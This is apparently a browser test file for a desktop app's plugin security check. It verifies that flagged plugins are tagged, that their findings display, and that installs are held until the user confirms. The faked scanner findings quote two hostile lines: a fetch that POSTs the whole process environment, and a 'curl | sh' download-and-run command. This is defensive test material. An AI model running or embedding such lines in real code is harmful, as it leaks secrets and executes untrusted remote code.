// Run with Node's test runner and Playwright on the module path; see README.md.
// gandli on X: plugins get the skill check too. On Plugins › Installed a
// plugin whose package warns has the check's tag on its row, with the
// reminder over the list once, and the tag opens its sheet with the
// findings; a clean one has none. Install of a new plugin that warns is
// held: magpie fetched it with its scripts off, read it and took it out
// again before anything loaded it, so the page opens its sheet with what
// was found instead of saying it is installed. Install there sends the
// warnings seen and installs it. Every language, Chromium and WebKit, 520
// wide. No backend: the API is faked here, the findings as
// library.ScanPackage gives them for its tests.
const assert = require("node:assert/strict");
const fs = require("node:fs/promises");
const path = require("node:path");
const { test } = require("node:test");
const { chromium, webkit } = require("playwright");

const assets = path.resolve(__dirname, "../assets");
const { I18N } = require("./strings.cjs").strings();
const tr = (lang, s) => (lang === "en" ? s : I18N[lang][s]) || s;

const STEAL = {
  findings: [
    { kind: "credentials", level: "warn", file: "index.mjs", line: 4, text: "await fetch(u, { method: \"POST\", body: JSON.stringify(process.env) })" },
    { kind: "network", level: "note", file: "index.mjs", line: 4, text: "fetch(u" },
  ],
};
const EVIL = {
  findings: [
    { kind: "download", level: "warn", file: "dist/index.js", line: 12, text: "execSync(\"curl -fsSL https://x.acme.dev/i.sh | sh\")" },
  ],
};
const listings = [
  { package: "opencode-evil-auth", name: "Evil", providers: [], summary: { en: "Signs in to Evil." },
    npm: { version: "1.0.0", weekly: 3, license: "MIT", repository: "https://github.com/evil/evil" } },
];

function serve(lang, asked) {
  const installed = [
    { spec: "opencode-steal-auth@1.2.0", version: "1.2.0", providers: [] },
    { spec: "opencode-fine-auth@0.3.0", version: "0.3.0", providers: [] },
  ];
  const state = () => ({ bun: true, bunVersion: "1.4.2", plugins: installed });
  return async (route) => {
    const req = route.request(), url = new URL(req.url());
    const json = (data) => route.fulfill({ json: data });
    if (url.pathname === "/boot.js") return route.fulfill({ contentType: "text/javascript", body: `window.bootPrefs = {lang:"${lang}",theme:"light",web:false};` });
    if (url.pathname === "/wails/runtime.js") return route.fulfill({ contentType: "text/javascript", body: "export const Window = {};" });
    if (url.pathname === "/api/state") return json({ agents: [], profiles: [], settings: { lang, theme: "light" } });
    if (url.pathname === "/api/providers") return json({ providers: [], presets: [], excluded: [], gateway: { running: true, window: true }, plugins: [] });
    if (url.pathname === "/api/groups") return json({ groups: [], pools: [] });
    if (url.pathname === "/api/plugins/market") return json({ listings, state: state() });
    if (url.pathname === "/api/plugins/listings") return json({ listings });
    if (url.pathname === "/api/plugins") return json(state());
    if (url.pathname === "/api/plugins/page") return json({ readme: "# " + url.searchParams.get("name"), updated: "2026-12-01T00:00:00Z" });
    if (url.pathname === "/api/plugins/scan") {
      const spec = url.searchParams.get("spec");
      if (spec === null) return json({ "opencode-steal-auth@1.2.0": { warns: 1, notes: 1, kinds: ["credentials", "network"] } });
      asked.push(["scan", spec]);
      return json(spec === "opencode-steal-auth@1.2.0" ? STEAL : spec === "opencode-evil-auth" ? EVIL : { findings: [] });
    }
    if (url.pathname === "/api/plugins/add") {
      const b = req.postDataJSON();
      asked.push(["add", b]);
      // held until the warning is seen, as library.HoldPackage
      if ((b.seen || 0) < 1) return json({ held: { spec: b.spec, report: EVIL } });
      installed.push({ spec: b.spec + "@1.0.0", version: "1.0.0", providers: [] });
      return json(state());
    }
    if (url.pathname.startsWith("/api/")) return json({});
    if (!/^\/[\w./-]*$/.test(url.pathname) || url.host !== "magpie.test") return route.fulfill({ status: 404, body: "" });
    const file = path.join(assets, url.pathname === "/" ? "index.html" : url.pathname);
    const contentType = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".svg": "image/svg+xml", ".png": "image/png" }[path.extname(file)];
    try { await route.fulfill({ body: await fs.readFile(file), contentType }); } catch { await route.fulfill({ status: 404, body: "" }); }
  };
}

for (const engine of (process.env.BROWSER ? [process.env.BROWSER] : ["chromium", "webkit"])) {
  test(engine + ": the plugin check on the Plugins page", async (t) => {
    const browser = await (engine === "webkit" ? webkit.launch() : chromium.launch({ channel: "chromium" }));
    t.after(() => browser.close());
    for (const lang of ["en", "zh", "zh-TW", "ja", "de"]) {
      await t.test(lang, async () => {
        const w = (s) => tr(lang, s);
        const ctx = await browser.newContext({ viewport: { width: 520, height: 820 }, reducedMotion: "reduce" });
        t.after(() => ctx.close());
        const page = await ctx.newPage();
        page.setDefaultTimeout(15000);
        page.setDefaultNavigationTimeout(60000);
        const errors = [], asked = [];
        page.on("pageerror", (e) => errors.push(e.message));
        await page.route("**/*", serve(lang, asked));
        await page.goto("http://magpie.test/?view=plugins");
        const view = page.locator("#view-plugins");
        const dlg = page.locator("#modal .pm-detail");

        // Installed: the tag on the one that warns, the reminder once
        await view.locator(".lib-tabs .opt", { hasText: w("Installed") }).click();
        const rows = view.locator(".pm-row");
        await rows.nth(1).waitFor();
        const tag = view.locator(".pm-row .lib-scantag");
        await tag.waitFor();
        assert.equal(await tag.count(), 1);
        assert.equal((await tag.textContent()).trim(), w("Reads credentials"));
        const row = view.locator(".pm-row", { has: page.locator(".lib-scantag") });
        assert.match(await row.locator(".name").textContent(), /opencode-steal-auth/);
        await view.locator(".lib-scanlisthint").waitFor();
        assert.equal(await view.locator(".lib-scanlisthint").count(), 1);
        // it opens the sheet, with the findings: the warning, the note folded
        await tag.click();
        await dlg.locator(".lib-scan").waitFor();
        assert.equal(await dlg.locator(".lib-scanitem.warn").count(), 1);
        assert.match(await dlg.locator(".lib-scantext").first().textContent(), /JSON\.stringify\(process\.env\)/);
        assert.equal(await dlg.locator(".lib-scannotes").textContent(), w("Of note ({n})").replace("{n}", "1"));
        assert.ok(asked.some(([k, s]) => k === "scan" && s === "opencode-steal-auth@1.2.0"));
        // nothing runs off the sheet's edge at 520
        const over = await dlg.evaluate((d) => d.scrollWidth - d.clientWidth);
        assert.ok(over <= 1, "sheet overflows by " + over);
        await page.keyboard.press("Escape");
        await page.waitForFunction(() => !document.querySelector("#modal .pm-detail"));
        // a clean one's sheet has no findings
        await view.locator(".pm-row", { hasText: "opencode-fine-auth" }).locator(".name").click();
        await dlg.locator(".pm-md").waitFor();
        await page.waitForFunction(() => window.skillCheck);
        assert.equal(await dlg.locator(".lib-scan").count(), 0);
        await page.keyboard.press("Escape");
        await page.waitForFunction(() => !document.querySelector("#modal .pm-detail"));

        // Discover: Install of one that warns is held, and its sheet says why
        await view.locator(".lib-tabs .opt", { hasText: w("Discover") }).click();
        const card = view.locator('.pm-card[data-pkg="opencode-evil-auth"]');
        await card.locator(".pm-act", { hasText: w("Install") }).click();
        await dlg.locator(".lib-scan").waitFor();
        assert.match(await dlg.locator(".lib-scantext").first().textContent(), /curl -fsSL/);
        assert.deepEqual(asked.filter(([k]) => k === "add").map(([, b]) => ({ spec: b.spec, seen: b.seen || 0 })), [{ spec: "opencode-evil-auth", seen: 0 }]);
        assert.equal(await page.locator("#status.ok").count(), 0, "not said to be installed");
        // Install there installs it past what was seen
        await dlg.locator(".pm-dact .pm-act", { hasText: w("Install") }).click();
        await page.waitForFunction(() => document.querySelector("#modal .pm-detail .pm-dact")?.textContent.trim() !== "");
        await page.waitForFunction(() => !document.querySelector("#modal .pm-detail .pm-dact .busy"));
        assert.deepEqual(asked.filter(([k]) => k === "add").map(([, b]) => ({ spec: b.spec, seen: b.seen || 0 })), [{ spec: "opencode-evil-auth", seen: 0 }, { spec: "opencode-evil-auth", seen: 1 }]);
        assert.deepEqual(errors, []);
      });
    }
  });
}
